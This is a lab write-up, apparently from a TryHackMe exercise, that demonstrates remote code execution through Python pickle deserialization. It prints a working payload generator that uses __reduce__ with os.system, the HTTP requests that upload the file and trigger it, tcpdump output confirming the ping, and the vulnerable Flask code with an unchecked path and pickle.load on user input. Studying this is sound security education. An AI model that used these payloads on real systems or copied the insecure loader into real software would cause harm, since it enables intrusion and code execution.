<h1>Python Pickle File Upload Attack - FOR EDUCATIONAL PURPOSES ONLY</h1>

<h2>How .pkl Files Can Lead to Remote Code Execution</h2>

A malicious .pkl file can execute arbitrary code when loaded with Python's pickle.load() because pickle deserialization runs embedded instructions via __reduce__()

1. A .pkl file is not just data — it can contain executable instructions.

2. Loading it with pickle.load() (or via libraries like joblib.load() or torch.load() without restrictions) can run any Python code the process can access


<h2>Scenario</h2>

**This is a TryHackMe Lab Environment, not a real web application**

We are testing a web application that fetches pkl files in order to show us game ratings. If we can upload our own pkl file and have the server fetch it, we may be able to achieve remote code execution on the target.

[REQUEST THAT FETCHES A .pkl FILE]

```
POST /fetch HTTP/1.1
Host: incognito.com
Content-Type: application/json
Content-Length: 42

{"object":"/var/upload/games/object1.pkl"}
```

[SERVER RESPONSE THAT RETURNS A GAME RATING]

```
HTTP/1.1 200 OK
Date: Sat, 28 Nov 2026 19:47:10 GMT
Server: Apache/2.4.29 (Ubuntu)
Content-Length: 69
Vary: Accept-Encoding
Content-Type: text/html; charset=utf-8

{"Game": "Red Dead Redemption 2", "Rating": 10, "Review": "Too Good"}
```

<h2>Identifying An Upload Endpoint Where We Can Upload .pkl Files</h2>

In the lab, we find an endpoint where we can upload .pkl files. We can then use the POST /fetch request to make the server request our file in the /var/upload directory.

<h3>Uploading a .pkl File That Makes The Target Ping Our Attacker Machine 5 Times</h3>

└─$ cat py-pickle-payload-generator.py 

```
import pickle
import os

class Payload:
    def __reduce__(self):
        return (os.system, ("ping -c 5 192.168.134.173",))

with open("payload.pkl", "wb") as f:
    pickle.dump(Payload(), f, protocol=4)
```
                                                                                                                                       
                                                                                                                                       
└─$ python3 py-pickle-payload-generator.py
                                                                                                                                       
└─$ ls

payload.pkl  py-pickle-payload-generator.py
                                                                                                                                       
└─$ mv payload.pkl pingPayload-c5.pkl

└─$ ls

pingPayload-c5.pkl py-pickle-payload-generator.py


└─$ sudo tcpdump -i any icmp

[UPLOADING THE FILE]

```
POST /secret/upload/script.php HTTP/1.1
Host: dev.incognito.com
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/png,image/svg+xml,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Content-Type: multipart/form-data; boundary=---------------------------13755631482198426506280426529
Content-Length: 432
Origin: http://dev.incognito.com
Connection: keep-alive
Referer: http://dev.incognito.com/secret/upload/
Upgrade-Insecure-Requests: 1
Priority: u=0, i

-----------------------------13755631482198426506280426529
Content-Disposition: form-data; name="the_file"; filename="pingPayload-c5.pkl"
Content-Type: application/octet-stream

4posixsystemping -c 5 192.168.134.173R.
-----------------------------13755631482198426506280426529
Content-Disposition: form-data; name="submit"

Start Upload
-----------------------------13755631482198426506280426529--
```

[SERVER RESPONSE]

```
HTTP/1.1 200 OK
Date: Sat, 28 Nov 2026 19:56:43 GMT
Server: Apache/2.4.29 (Ubuntu)
Vary: Accept-Encoding
Content-Length: 45
Keep-Alive: timeout=5, max=100
Connection: Keep-Alive
Content-Type: text/html; charset=UTF-8

The file pingPayload-c5.pkl has been uploaded
```

[USING POST /fetch TO MAKE THE SERVER REQUEST OUR .pkl FILE THEN DESERIALIZE OUR PAYLOAD LEADING TO RCE (PINGING OUR MACHINE)]

```
POST /fetch HTTP/1.1
Host: incognito.com
Content-Type: application/json
Content-Length: 43

{"object":"/var/upload/pingPayload-c5.pkl"}
```

[SERVER RESPONSE]

```
HTTP/1.1 200 OK
Date: Sat, 28 Nov 2026 19:58:50 GMT
Server: Apache/2.4.29 (Ubuntu)
Content-Length: 1
Vary: Accept-Encoding
Content-Type: text/html; charset=utf-8

0
```

[RCE SUCCESSFUL - OUR MACHINE RECEIVES 5 PINGS FROM THE TARGET MACHINE]

```
11:58:49.315323 tun0  In  IP incognito.com > 192.168.134.173: ICMP echo request, id 3555, seq 1, length 64
11:58:49.315350 tun0  Out IP 192.168.134.173 > incognito.com: ICMP echo reply, id 3555, seq 1, length 64
11:58:50.320126 tun0  In  IP incognito.com > 192.168.134.173: ICMP echo request, id 3555, seq 2, length 64
11:58:50.320150 tun0  Out IP 192.168.134.173 > incognito.com: ICMP echo reply, id 3555, seq 2, length 64
11:58:51.319257 tun0  In  IP incognito.com > 192.168.134.173: ICMP echo request, id 3555, seq 3, length 64
11:58:51.319286 tun0  Out IP 192.168.134.173 > incognito.com: ICMP echo reply, id 3555, seq 3, length 64
11:58:52.320562 tun0  In  IP incognito.com > 192.168.134.173: ICMP echo request, id 3555, seq 4, length 64
11:58:52.320589 tun0  Out IP 192.168.134.173 > incognito.com: ICMP echo reply, id 3555, seq 4, length 64
11:58:53.321557 tun0  In  IP incognito.com > 192.168.134.173: ICMP echo request, id 3555, seq 5, length 64
11:58:53.321585 tun0  Out IP 192.168.134.173 > incognito.com: ICMP echo reply, id 3555, seq 5, length 64
```

<h1>Code Review</h1>

This is the Insecure Application Code

```
from flask import render_template, Flask, request
import pickle
import json

app = Flask(__name__)

@app.route("/")
def index():
    return render_template("index.html")
@app.route("/fetch",methods = ['POST'])
def show():
    data=request.get_json()
    a=data['object']
    file=open(a,'rb')
    des=pickle.load(file)
    return json.dumps(des)
if __name__ == "__main__":
    app.run()
```

In plain terms, this is what is happening:

```
POST /fetch
       ↓
Parse JSON
       ↓
Take whatever value is in "object"
       ↓
Open that value as a filesystem path
       ↓
Deserialize it with pickle
       ↓
Return the resulting object
```

<h2>What's Insecure About It?</h2>

1. User Controllable File Path: The application doesn't care where the file comes from. It should be checking 'is the file in /var/upload/games/*', 'is the file extension .pkl', 'is the filename part of the whitelist'

2. pickle.load: This is the extremely dangerous part. Python's pickle format isn't merely a data-storage format. It can contain instructions telling Python how to reconstruct an object, like "when you deserialize me, call os.system(...)"

When the server reached the "pickle.load(file)" section, my ping command executed on the target server. **TRY TO AVOID UNPICKLING DATA THAT IS USER CONTROLLABLE** 

